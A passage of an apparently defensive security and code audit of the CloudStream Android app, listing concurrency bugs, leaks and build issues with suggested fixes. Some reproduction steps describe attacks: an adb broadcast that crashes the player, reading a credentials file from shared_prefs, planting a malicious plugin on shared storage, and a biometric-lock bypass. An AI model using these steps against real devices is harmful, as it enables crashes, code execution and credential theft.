  Inspect `DownloadManager.kt:1128` to ensure `delay(100)` is not enclosed within `fileMutex.withLock`.

---

#### - [ ] [ISSUE-COR-04] Unsynchronized Primitive Writes and Race Conditions in DownloadMetaData
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/utils/downloader/DownloadManager.kt:535-553, 686-744, 753-774`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **High**
- **Description**: In `DownloadMetaData`, progress fields (`bytesDownloaded`, `bytesWritten`, `hlsProgress`, `hlsWrittenProgress`) are plain `var` primitives without `@Volatile` or synchronization. Multiple parallel chunk downloaders mutate these fields concurrently across `Dispatchers.IO`. Furthermore, the code contains author admissions: `// push all events, this *should* not crash, TODO MUTEX?`. On 32-bit CPU architectures, 64-bit Long updates are not atomic, causing torn reads and writes.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // DownloadManager.kt:535-553
  var bytesDownloaded: Long = 0,
  var bytesWritten: Long = 0,
  var hlsProgress: Int = 0,
  var hlsWrittenProgress: Int = 0,

  // DownloadManager.kt:732
  // push all events, this *should* not crash, TODO MUTEX?
  ```
- **Reproduction / Trigger**: Download large video files using parallel connection streams on multi-core or 32-bit devices.
- **Impact Analysis**: Incorrect progress calculations, UI progress bar jittering or jumping backwards, and potential data corruption.
- **Recommended Fix**:
  Convert progress trackers to atomic types (`AtomicLong`, `AtomicInteger`) and synchronize notification callbacks:
  ```kotlin
  val bytesDownloaded = AtomicLong(0)
  val bytesWritten = AtomicLong(0)
  val hlsProgress = AtomicInteger(0)
  ```
- **Verification Command / Method**:
  Inspect `DownloadMetaData` in `DownloadManager.kt:535-553` to verify thread-safe types.

---

#### - [ ] [ISSUE-COR-05] Prefix Collision in SubtitleUtils Deletes Other Episodes' Subtitles
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/utils/SubtitleUtils.kt:40-56`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **High**
- **Description**: `SubtitleUtils.isMatchingSubtitle` checks if a subtitle filename matches a video's clean display name using `startsWith(cleanDisplay, ignoreCase = true)`. Because `cleanDisplayName("Show S01E010").startsWith("Show S01E01")` returns `true`, deleting subtitles for Episode 1 causes the downloader to delete subtitles belonging to Episodes 10 through 19.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // SubtitleUtils.kt:40-56
  fun isMatchingSubtitle(name: String, display: String, cleanDisplay: String): Boolean {
      if (cleanDisplay.isBlank()) return false
      val hasValidExtension = allowedExtensions.any { name.endsWith(it, ignoreCase = true) }
      val isNotDisplayName = !name.equals(display, ignoreCase = true)
      val startsWithCleanDisplay = cleanDisplayName(name).startsWith(cleanDisplay, ignoreCase = true)
      return hasValidExtension && isNotDisplayName && startsWithCleanDisplay
  }
  ```
- **Reproduction / Trigger**: Download episodes 1 and 10 of any series with subtitles, then delete or re-download episode 1.
- **Impact Analysis**: Unintended permanent deletion of local subtitle files for other episodes.
- **Recommended Fix**:
  Use word-boundary or delimiter-aware matching instead of bare `startsWith`:
  ```kotlin
  fun isMatchingSubtitle(name: String, display: String, cleanDisplay: String): Boolean {
      if (cleanDisplay.isBlank()) return false
      val hasValidExtension = allowedExtensions.any { name.endsWith(it, ignoreCase = true) }
      val isNotDisplayName = !name.equals(display, ignoreCase = true)
      val cleanName = cleanDisplayName(name)
      val matchesExactPrefix = cleanName.equals(cleanDisplay, ignoreCase = true) ||
              cleanName.matches(Regex("^" + Regex.escape(cleanDisplay) + "[._ -].*", RegexOption.IGNORE_CASE))
      return hasValidExtension && isNotDisplayName && matchesExactPrefix
  }
  ```
- **Verification Command / Method**:
  Run a test: `isMatchingSubtitle("Show S01E010.srt", "Show S01E01.mp4", "Show S01E01")` must return `false`.

---

#### - [ ] [ISSUE-COR-06] Broken Mutual Exclusion in APIHolder Reassigning AtomicList
- **Exact File Path & Line Number(s)**: `library/src/commonMain/kotlin/com/lagradost/cloudstream3/MainAPI.kt:131-164`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **High**
- **Description**: In `APIHolder`, `apis.withLock { apis = apis + plugin }` locks on the current instance of `apis`, then reassigns `apis` to a brand new instance. Concurrent threads calling `addPluginMapping` subsequently lock on the *new* instance, completely bypassing synchronization with threads holding the lock on the previous instance.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // MainAPI.kt:131-164
  var apis: AtomicList<MainAPI> = atomicListOf()
  var apiMap: Map<String, Int>? = null

  fun addPluginMapping(plugin: MainAPI) {
      apis.withLock {
          apis = apis + plugin // Reassigns the lock target!
      }
      initMap(true)
  }
  ```
- **Reproduction / Trigger**: Register plugins dynamically across multiple background coroutines simultaneously.
- **Impact Analysis**: Lost plugin registrations, race conditions in `apiMap` generation, and intermittent `IndexOutOfBoundsException` during provider lookups.
- **Recommended Fix**:
  Lock on a dedicated, final lock object:
  ```kotlin
  private val apisLock = SynchronizedObject()
  fun addPluginMapping(plugin: MainAPI) {
      synchronized(apisLock) {
          apis = apis + plugin
          initMap(true)
      }
  }
  ```
- **Verification Command / Method**:
  Inspect `MainAPI.kt:131-164` to verify the lock target is not reassigned inside the critical section.

---

#### - [ ] [ISSUE-COR-07] Exported PiP BroadcastReceiver Leaked on Activity Destruction + Remote Denial of Service Crash
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/ui/player/PlayerView.kt:174, 504-530`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **High**
- **Description**: In `PlayerView.kt`, `pipReceiver` is registered as `RECEIVER_EXPORTED` when entering Picture-in-Picture mode, but is only unregistered when transitioning back to fullscreen. If the user dismisses the PiP window via the system 'X', the activity is destroyed without unregistering the receiver, leaking the `Activity` context. Furthermore, `onReceive` indexes `CSPlayerEvent.entries[intent.getIntExtra(EXTRA_CONTROL_TYPE, 0)]` directly without bounds checking, allowing any third-party app to crash CloudStream.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // PlayerView.kt:504-530
  if (isInPictureInPictureMode) {
      pipReceiver = object : BroadcastReceiver() {
          override fun onReceive(context: Context, intent: Intent) {
              if (ACTION_MEDIA_CONTROL != intent.action) return
              player.handleEvent(
                  CSPlayerEvent.entries[intent.getIntExtra(EXTRA_CONTROL_TYPE, 0)], // CRASHES IF OUT OF BOUNDS!
                  source = PlayerEventSource.UI
              )
          }
      }
      val filter = IntentFilter().apply { addAction(ACTION_MEDIA_CONTROL) }
      activity?.registerReceiver(pipReceiver, filter, Context.RECEIVER_EXPORTED)
  } else {
      pipReceiver?.let { safe { activity?.unregisterReceiver(it) } }
  }
  ```
- **Reproduction / Trigger**: Dismiss PiP window by tapping 'X', or send `adb shell am broadcast -a ... --ei control_type 9999`.
- **Impact Analysis**: Activity memory leak (`ReceiverDispatcher` retention) and remote Denial-of-Service (DoS) crash triggered by any installed app.
- **Recommended Fix**:
  Unregister `pipReceiver` in `onDetachedFromWindow()` or `PlayerView.release()`. Safely validate event indices:
  ```kotlin
  val controlType = intent.getIntExtra(EXTRA_CONTROL_TYPE, -1)
  val event = CSPlayerEvent.entries.getOrNull(controlType) ?: return
  player.handleEvent(event, source = PlayerEventSource.UI)
  ```
- **Verification Command / Method**:
  Verify bounds check with `getOrNull` in `PlayerView.kt:510` and lifecycle unregistration in `onDetachedFromWindow`.

---

#### - [ ] [ISSUE-COR-08] Static ActivityResultLauncher in CommonActivity Overwritten and Leaked
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/CommonActivity.kt:260-273`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **High**
- **Description**: `CommonActivity.init()` registers an activity result contract and stores the resulting `ActivityResultLauncher` in a static property: `MainActivity.activityResultLauncher = componentActivity.registerForActivityResult(...)`. If another activity calls `init()`, the previous launcher is overwritten, and the static variable holds a strong reference to the destroyed `Activity`.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // CommonActivity.kt:260-273
  MainActivity.activityResultLauncher =
      componentActivity.registerForActivityResult(ActivityResultContracts.StartActivityForResult()) { result ->
          ...
      }
  ```
- **Reproduction / Trigger**: Open activities that invoke `CommonActivity.init()` and rotate the screen or navigate between activities.
- **Impact Analysis**: Memory leak of Activity instances and dropped activity results.
- **Recommended Fix**:
  Scope the result launcher to the specific activity instance, or clear `MainActivity.activityResultLauncher = null` in `onDestroy()`.
- **Verification Command / Method**:
  Inspect `CommonActivity.kt:260` to ensure static retention of Activity references is eliminated.

---

#### - [ ] [ISSUE-COR-09] VideoDownloadService Started via Notification Never Calls stopSelf()
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/services/VideoDownloadService.kt:20-44`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **High**
- **Description**: `VideoDownloadService` is an Android `Service` invoked by notification action buttons (resume, pause, delete). In `onStartCommand()`, it dispatches coroutines using `downloadScope.launch { ... }` and returns `START_NOT_STICKY`. However, it never calls `stopSelf(startId)`.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // VideoDownloadService.kt:20-44
  override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
      if (intent != null) {
          ...
          downloadScope.launch { ... }
      }
      return START_NOT_STICKY // Never calls stopSelf()!
  }
  ```
- **Reproduction / Trigger**: Click "Resume" or "Pause" on any download notification.
- **Impact Analysis**: The service remains running in the background indefinitely, consuming OS process memory and increasing battery drain.
- **Recommended Fix**:
  Invoke `stopSelf(startId)` once the dispatched coroutine finishes:
  ```kotlin
  downloadScope.launch {
      try {
          // handle action
      } finally {
          stopSelf(startId)
      }
  }
  ```
- **Verification Command / Method**:
  Inspect `VideoDownloadService.kt` to ensure `stopSelf` is called on all paths.

---

#### - [ ] [ISSUE-COR-10] BackupWorkManager Marks doWork() Success Immediately While Backup Writes Asynchronously
- **Exact File Path & Line Number(s)**:
  - `app/src/main/java/com/lagradost/cloudstream3/services/BackupWorkManager.kt:93-95`
  - `app/src/main/java/com/lagradost/cloudstream3/utils/BackupUtils.kt:209`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **High**
- **Description**: In `BackupWorkManager.doWork()`, the worker calls `BackupUtils.backup(context)` and immediately returns `Result.success()`. However, `BackupUtils.backup` is not a suspending function; it launches an un-awaited background coroutine via `ioSafe { ... }`.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // BackupWorkManager.kt:93-95
  BackupUtils.backup(context)
  return Result.success()

  // BackupUtils.kt:209
  fun backup(context: Context?) = ioSafe { ... }
  ```
- **Reproduction / Trigger**: Trigger an automated scheduled backup via WorkManager.
- **Impact Analysis**: WorkManager considers the job finished instantly and releases its wakelock, allowing the Android OS to terminate the process mid-write, leading to truncated or corrupted backup files.
- **Recommended Fix**:
  Convert `BackupUtils.backup` to a `suspend fun` and await it in `BackupWorkManager`:
  ```kotlin
  // BackupWorkManager.kt
  val success = BackupUtils.backupSuspend(context)
  return if (success) Result.success() else Result.retry()
  ```
- **Verification Command / Method**:
  Inspect `BackupWorkManager.kt:93` to confirm the backup operation is awaited before returning `Result.success()`.

---

#### - [ ] [ISSUE-COR-11] SubscriptionWorkManager Unbounded Parallel Downloads & Memory Pressure
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/services/SubscriptionWorkManager.kt:134-215`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **High**
- **Description**: In `SubscriptionWorkManager`, `subscriptions.amap { ... }` launches unbounded concurrent coroutines for all subscribed titles. Inside each coroutine, `context.getImageBitmapFromUrl` decodes full-resolution bitmap posters. Furthermore, `++progress` is an unsynchronized mutation of a shared primitive from multiple threads.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // SubscriptionWorkManager.kt:134-215
  subscriptions.amap { savedData ->
      val poster = ioWork {
          savedData.posterUrl?.let { url ->
              context.getImageBitmapFromUrl(url, savedData.posterHeaders)
          }
      }
      updateProgress(max, ++progress, false) // Data race on ++progress!
  }
  ```
- **Reproduction / Trigger**: Run subscription sync with 50+ bookmarked shows on a low-memory device.
- **Impact Analysis**: Java heap exhaustion (`OutOfMemoryError`), background process termination, and incorrect progress reporting.
- **Recommended Fix**:
  Limit parallel concurrency using a `Semaphore` or chunked processing, and use `AtomicInteger` for progress tracking:
  ```kotlin
  val progress = AtomicInteger(0)
  val semaphore = Semaphore(3)
  subscriptions.map { savedData ->
      semaphore.withPermit {
          // process subscription
          updateProgress(max, progress.incrementAndGet(), false)
      }
  }
  ```
- **Verification Command / Method**:
  Inspect `SubscriptionWorkManager.kt:134` to confirm concurrency throttling.

---

#### - [ ] [ISSUE-COR-12] Subtitle Parser Offset and Length Index Corruption
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/ui/player/CustomSubtitleDecoderFactory.kt:287-346`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **High**
- **Description**: `CustomSubtitleDecoderFactory` decodes incoming subtitle data bytes into a UTF-8 string without slicing by `offset` and `length`. It then converts the entire decoded string back to a byte array (`str.toByteArray()`) and passes `minOf(array.size, offset)` and `minOf(array.size, length)` to `realDecoder?.parse(...)`. Because the string conversion and slicing change array bounds, `offset` and `length` point to invalid byte positions.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // CustomSubtitleDecoderFactory.kt:287-346
  val inputString = getStr(data).first
  ...
  val array = str.toByteArray()
  realDecoder?.parse(
      array,
      minOf(array.size, offset),
      minOf(array.size, length),
      outputOptions,
      customOutput
  )
  ```
- **Reproduction / Trigger**: Play media with embedded or external ASS/SSA subtitles where subtitle chunks are delivered with non-zero buffer offsets.
- **Impact Analysis**: Subtitle decoding crashes with `IndexOutOfBoundsException` or corrupted subtitle cue timing and text.
- **Recommended Fix**:
  Slice the buffer using `offset` and `length` before decoding the string, and pass `0` and `array.size` to `realDecoder`.
- **Verification Command / Method**:
  Verify buffer slicing logic in `CustomSubtitleDecoderFactory.kt:287-346`.

---

#### - [ ] [ISSUE-COR-13] safeApiCall Converts CancellationException to Resource.Failure
- **Exact File Path & Line Number(s)**: `library/src/commonMain/kotlin/com/lagradost/cloudstream3/mvvm/ArchComponentExt.kt:203-207, 214-225`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **High**
- **Description**: In `ArchComponentExt.kt`, `safeApiCall` catches `CancellationException` and converts it into `Resource.Failure` unless `throwable.cause` is null. In structured coroutines, cancelling a coroutine scope must propagate `CancellationException` to terminate jobs cleanly. Swallowing it prevents proper cancellation cascades in ViewModels.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // ArchComponentExt.kt:203-207
  is CancellationException -> {
      throwable.cause?.let {
          throwAbleToResource(it)
      } ?: safeFail(throwable)
  }
  ```
- **Reproduction / Trigger**: Navigate away from a ViewModel while an API request is running.
- **Impact Analysis**: Coroutines fail to cancel, emitting failure error toasts/states to UI observers of destroyed fragments.
- **Recommended Fix**:
  Always rethrow `CancellationException`:
  ```kotlin
  if (throwable is CancellationException) throw throwable
  ```
- **Verification Command / Method**:
  Inspect `ArchComponentExt.kt:203-207` to confirm `CancellationException` is rethrown.

---

#### - [ ] [ISSUE-COR-14] DownloadedPlayerActivity moveTaskToBack Prevents Player Termination & Leaks Decoders
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/ui/player/DownloadedPlayerActivity.kt:77, 63-76`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **High**
- **Description**: In `DownloadedPlayerActivity.kt`, the back press callback executes `moveTaskToBack(true)` instead of finishing the activity. Because the activity is merely backgrounded rather than finished, ExoPlayer instances, hardware video decoders (`MediaCodec`), and audio tracks remain held in memory.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // DownloadedPlayerActivity.kt:77
  attachBackPressedCallback("DownloadedPlayerActivity") { moveTaskToBack(true) }
  ```
- **Reproduction / Trigger**: Open downloaded playback and press the device back button.
- **Impact Analysis**: Hardware decoder exhaustion, preventing other media playback until the app process is killed.
- **Recommended Fix**:
  Finish the activity cleanly on back press:
  ```kotlin
  attachBackPressedCallback("DownloadedPlayerActivity") { finishAndRemoveTask() }
  ```
- **Verification Command / Method**:
  Verify back press behavior in `DownloadedPlayerActivity.kt:77`.

---

#### - [ ] [ISSUE-SEC-04] Insecure Dynamic Code Loading from Shared External Storage (`/sdcard`)
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/plugins/PluginManager.kt:186-189, 210-221, 611`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **High**
- **Description**: CloudStream defines `LOCAL_PLUGINS_PATH` on shared external storage (`/sdcard/Cloudstream3/plugins/`). When scanning for local plugins, it enumerates files in this directory and directly loads them using `PathClassLoader`. Any app with storage access can drop arbitrary dex/apk code into this directory.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // PluginManager.kt:186-189
  private val CLOUD_STREAM_FOLDER =
      Environment.getExternalStorageDirectory().absolutePath + "/Cloudstream3/"
  private val LOCAL_PLUGINS_PATH = CLOUD_STREAM_FOLDER + "plugins"

  // PluginManager.kt:611
  val loader = PathClassLoader(filePath, context.classLoader)
  ```
- **Reproduction / Trigger**: Place a malicious `.cs3` or `.zip` file into `/sdcard/Cloudstream3/plugins/`.
- **Impact Analysis**: Local Privilege Escalation and Arbitrary Code Execution. Untrusted bytecode is loaded into CloudStream's process, inheriting all permissions including `MANAGE_EXTERNAL_STORAGE` and `REQUEST_INSTALL_PACKAGES`.
- **Recommended Fix**:
  Restrict dynamic code loading strictly to internal app-private storage (`context.codeCacheDir` or `context.filesDir`). Set permissions to read-only before loading, and reject executable files originating from `Environment.getExternalStorageDirectory()`.
- **Verification Command / Method**:
  Inspect `PluginManager.kt:186-189` and verify plugins are only loaded from app-internal storage.

---

#### - [ ] [ISSUE-SEC-05] Default Third-Party Plugin Repository Fetched and Executed Without Signature Verification
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/plugins/RepositoryManager.kt:109-119`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **High**
- **Description**: `RepositoryManager.kt` hardcodes a default third-party repository (`phisher98/cloudstream-extensions-phisher`) hosted on GitHub. On fresh installations, plugins from this personal repository are automatically fetched, installed, and executed without cryptographic signature or checksum verification.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // RepositoryManager.kt:109-119
  const val DEFAULT_REPOSITORY_CODE = "864"
  val DEFAULT_REPOSITORY = RepositoryData(
      iconUrl = "https://raw.githubusercontent.com/phisher98/TVVVV/refs/heads/main/Icons/RepoIcon.png",
      name = "Phisher Repo",
      url = "https://raw.githubusercontent.com/phisher98/cloudstream-extensions-phisher/refs/heads/builds/repo.json",
      description = "Phisher Repository"
  )

  fun getPrebuiltRepositories(): Array<RepositoryData> {
      return getKey<Array<RepositoryData>>("PREBUILT_REPOSITORIES") ?: arrayOf(DEFAULT_REPOSITORY)
  }
  ```
- **Reproduction / Trigger**: Install CloudStream freshly and launch the app.
- **Impact Analysis**: Supply-chain compromise risk. If the third-party GitHub account or repository branch is compromised, malicious APKs will be delivered and executed across all CloudStream installations.
- **Recommended Fix**:
  Align with upstream CloudStream core policy: return `emptyArray()` by default (`getPrebuiltRepositories() { return emptyArray() }`). Require explicit user input to add repositories, or mandate digital signature verification against a trusted public key.
- **Verification Command / Method**:
  Inspect `RepositoryManager.kt:183` to ensure no unverified third-party repositories are bundled by default.

---

#### - [ ] [ISSUE-SEC-06] Biometric Authentication Lock Completely Bypassed on Single-Account Installations
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/ui/account/AccountSelectActivity2.kt:99-125, 131-146`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **High**
- **Description**: In `AccountSelectActivity2.onCreate`, lines 99-125 check whether only one account exists (`initialState.accounts.data.size == 1`). If true, it calls `navigateToMainActivity()` and immediately returns. The biometric lock check at line 131 is positioned *after* this return, meaning biometric authentication is completely bypassed on all single-account installations.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // AccountSelectActivity2.kt:99-125
  if (
      !isFromMainActivity &&
      !isEditingFromMainActivity &&
      (skipAccountSelection || initialState.accounts.data.size == 1) // Evaluates TRUE
  ) {
      val currentAccount = initialState.accounts.data[initialState.lastLoginKeyIndex]
      if (currentAccount != null && currentAccount.lockPin == null) {
          DataStoreHelper.setAccount(currentAccount, ...)
          navigateToMainActivity() // Bypasses authentication!
          return
      }
  }

  // AccountSelectActivity2.kt:131-146 (NEVER REACHED)
  if (
      !isFromMainActivity &&
      !isEditingFromMainActivity &&
      isLayout(PHONE) &&
      settings.security.biometrics.get() &&
      deviceHasPasswordPinLock(this)
  ) {
      startBiometricAuthentication(...)
  }
  ```
- **Reproduction / Trigger**: On a device with a single account, enable "Biometric Lock" in Settings. Force close and relaunch the app.
- **Impact Analysis**: Complete authentication bypass. The app opens immediately without requesting fingerprint or face unlock.
- **Recommended Fix**:
  Move the biometric authentication check to the beginning of `onCreate`, before account bypass logic:
  ```kotlin
  if (settings.security.biometrics.get() && deviceHasPasswordPinLock(this)) {
      startBiometricAuthentication {
          proceedToAccountOrMain()
      }
      return
  }
  ```
- **Verification Command / Method**:
  Review `AccountSelectActivity2.kt:99-146` to ensure the biometric check precedes `navigateToMainActivity()`.

---

#### - [ ] [ISSUE-SEC-07] Plaintext Credential, Password, and OAuth Token Storage in Unencrypted SharedPreferences
- **Exact File Path & Line Number(s)**:
  - `app/src/main/java/com/lagradost/cloudstream3/utils/DataStore.kt:102-108, 172-180`
  - `app/src/main/java/com/lagradost/cloudstream3/syncproviders/AccountManager.kt:40-54`
  - `app/src/main/java/com/lagradost/cloudstream3/syncproviders/AuthAPI.kt:45-50, 88-91`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **High**
- **Description**: Authentication tokens (`accessToken`, `refreshToken`) and plaintext user credentials (passwords stored in `AuthToken.payload` for services like OpenSubtitles) are serialized into unencrypted JSON and saved to standard Android SharedPreferences (`rebuild_preference.xml`).
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // DataStore.kt:102-108
  private fun getPreferences(context: Context): SharedPreferences {
      return context.getSharedPreferences(PREFERENCES_NAME, Context.MODE_PRIVATE)
  }

  // DataStore.kt:174-176
  getSharedPrefs().edit { putString(path, value?.toJsonLiteral()) }

  // AuthAPI.kt:45-49
  /** Sometimes AuthToken needs to be customized to store e.g. username/password */
  val payload: String? = null
  ```
- **Reproduction / Trigger**: Log into any provider account (e.g. OpenSubtitles or MAL), then inspect `/data/data/com.lagradost.cloudstream3/shared_prefs/rebuild_preference.xml`.
- **Impact Analysis**: Credential theft. Any rogue application with root access, ADB backup extraction, or device compromise can extract user passwords and persistent OAuth tokens.
- **Recommended Fix**:
  Use `EncryptedSharedPreferences` (Jetpack Security) backed by Android Keystore for sensitive credential storage:
  ```kotlin
  val masterKey = MasterKey.Builder(context)
      .setKeyScheme(MasterKey.KeyScheme.AES256_GCM)
      .build()
  val securePrefs = EncryptedSharedPreferences.create(
      context,
      "secure_prefs",
      masterKey,
      EncryptedSharedPreferences.PrefKeyEncryptionScheme.AES256_SIV,
      EncryptedSharedPreferences.PrefValueEncryptionScheme.AES256_GCM
  )
  ```
- **Verification Command / Method**:
  Verify sensitive token storage in `DataStore.kt` uses encryption.

---

### Section 3.3: Medium Severity Issues

#### - [ ] [ISSUE-BLD-05] `makeJar` / `copyJar` Task Fragility & Lifecycle Pollution
- **Exact File Path & Line Number(s)**: `app/build.gradle.kts:306-329`, `.github/workflows/prerelease.yml:58,79`
- **Domain / Category**: Build, Test, Lint & Tooling
- **Severity & Priority**: **Medium**
- **Description**: In `app/build.gradle.kts`, `copyJar` declares `dependsOn("build", ":library:jvmJar")`. Calling the generic `"build"` task triggers all 4 build variants and runs full unit tests and Android Lint, exacerbating the JVM Metaspace issue (ISSUE-BLD-01). Furthermore, `copyJar` hardcodes paths to `prereleaseDebug` classes, but `prerelease.yml` runs `assemblePrereleaseRelease` and `makeJar`, packaging debug classes into release distributions.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // app/build.gradle.kts:306-329
  tasks.register<Copy>("copyJar") {
      dependsOn("build", ":library:jvmJar")
      from("build/intermediates/compile_app_classes_jar/prereleaseDebug/bundlePrereleaseDebugClassesToCompileJar", ...)
      into("build/app-classes")
  }
  ```
- **Reproduction / Trigger**: Run `.\gradlew.bat makeJar`.
- **Impact Analysis**: Unreliable, slow build packaging with mismatched variant bytecodes in release JARs.
- **Recommended Fix**:
  Decouple `copyJar` from `"build"` and connect it directly to the specific compilation task output provider (e.g. `bundlePrereleaseReleaseClassesToCompileJar`).
- **Verification Command / Method**:
  Inspect `app/build.gradle.kts:306` to confirm dependency on specific task providers rather than `"build"`.

---

#### - [ ] [ISSUE-BLD-06] Skiko Version Incompatibility in Desktop and Shared Modules
- **Exact File Path & Line Number(s)**:
  - `gradle/libs.versions.toml:11, 59`
  - `desktopApp/build.gradle.kts:17-20`
  - `shared/build.gradle.kts:36-37`
- **Domain / Category**: Build, Test, Lint & Tooling
- **Severity & Priority**: **Medium**
- **Description**: `libs.versions.toml` pins Coil to `3.3.0` which depends on `skiko:0.9.4.2`, while Compose Multiplatform `1.12.0` requires `skiko:0.150.1`. Gradle emits compatibility warnings during desktop compilation.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```
  w: Skiko dependencies' versions are incompatible.
      io.coil-kt.coil3:coil-core-jvm:3.3.0
      \--- org.jetbrains.skiko:skiko:0.9.4.2 -> 0.150.1
  This may lead to compilation errors or unexpected behavior at runtime.
  ```
- **Reproduction / Trigger**: Run `.\gradlew.bat desktopApp:compileKotlinJvm`.
- **Impact Analysis**: Potential native graphics crashes and link errors on desktop platforms.
- **Recommended Fix**:
  Enforce a dependency constraint in `desktopApp/build.gradle.kts` aligning Skiko to `0.150.1`.
- **Verification Command / Method**:
  Run `.\gradlew.bat desktopApp:compileKotlinJvm` and verify no Skiko incompatibility warnings appear.

---

#### - [ ] [ISSUE-COR-15] Static ActivityResultLauncher in BackupUtils Leaks FragmentActivity
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/utils/BackupUtils.kt:260-264`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **Medium**
- **Description**: `BackupUtils.kt` holds a private top-level variable `private var restoreFileSelector: ActivityResultLauncher<Array<String>>? = null`. When `FragmentActivity.setUpBackup()` is called, it assigns the launcher to this static variable without ever clearing it on activity destroy.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // BackupUtils.kt:260-264
  private var restoreFileSelector: ActivityResultLauncher<Array<String>>? = null
  fun FragmentActivity.setUpBackup() {
      restoreFileSelector = registerForActivityResult(...)
  ```
- **Reproduction / Trigger**: Open Settings -> Backup & Restore, rotate the screen or press back.
- **Impact Analysis**: Permanent leak of the `FragmentActivity` context and all its attached views.
- **Recommended Fix**:
  Move the launcher into the Fragment/Activity lifecycle or provide a cleanup function to set `restoreFileSelector = null` in `onDestroy`.
- **Verification Command / Method**:
  Inspect `BackupUtils.kt:260` to ensure static launcher references are properly lifecycle-managed.

---

#### - [ ] [ISSUE-COR-16] Main-Thread Recursive Directory Deletion on CronetEngine Initialization
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/ui/player/CS3IPlayer.kt:787-791, 2026`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **Medium**
- **Description**: In `CS3IPlayer.kt`, initializing `CronetEngine` synchronously executes `cacheDirectory.deleteRecursively()` on the Android main thread. If the Cronet cache contains hundreds of files, this synchronous disk I/O causes UI frame drops and ANR (Application Not Responding) warnings.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // CS3IPlayer.kt:787-791
  val cacheDirectory = File(context.cacheDir, "CronetEngine")
  cacheDirectory.deleteRecursively() // DISK I/O ON MAIN THREAD!
  if (!cacheDirectory.exists()) {
      cacheDirectory.mkdirs()
  }
  ```
- **Reproduction / Trigger**: Start video playback after accumulated Cronet cache usage.
- **Impact Analysis**: UI stutter, dropped frames, and potential main thread ANR crashes.
- **Recommended Fix**:
  Offload Cronet cache maintenance to `Dispatchers.IO`:
  ```kotlin
  withContext(Dispatchers.IO) {
      val cacheDirectory = File(context.cacheDir, "CronetEngine")
      cacheDirectory.deleteRecursively()
      cacheDirectory.mkdirs()
  }
  ```
- **Verification Command / Method**:
  Verify `deleteRecursively()` in `CS3IPlayer.kt:788` is dispatched off the main thread.

---

#### - [ ] [ISSUE-COR-17] DynamicRangeCompressor Calculates pow() and ln() Per Sample in Audio Hot Path
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/ui/player/DynamicRangeCompressor.kt:166-175, 178-194, 263-266`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **Medium**
- **Description**: `DynamicRangeCompressor` processes audio samples in real time. Inside the per-sample inner loop, it repeatedly invokes `dbToLinear` and `linearToDb`, executing transcendental operations (`10f.pow(...)` and `ln(...)`) up to 48,000 times per second per channel.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // DynamicRangeCompressor.kt:166-175
  private fun dbToLinear(db: Float): Float = 10f.pow(db / 20f)
  private fun linearToDb(linear: Float): Float =
      if (linear <= 0f) -120f else (20.0 * ln(linear.toDouble()) / ln(10.0)).toFloat()
  ```
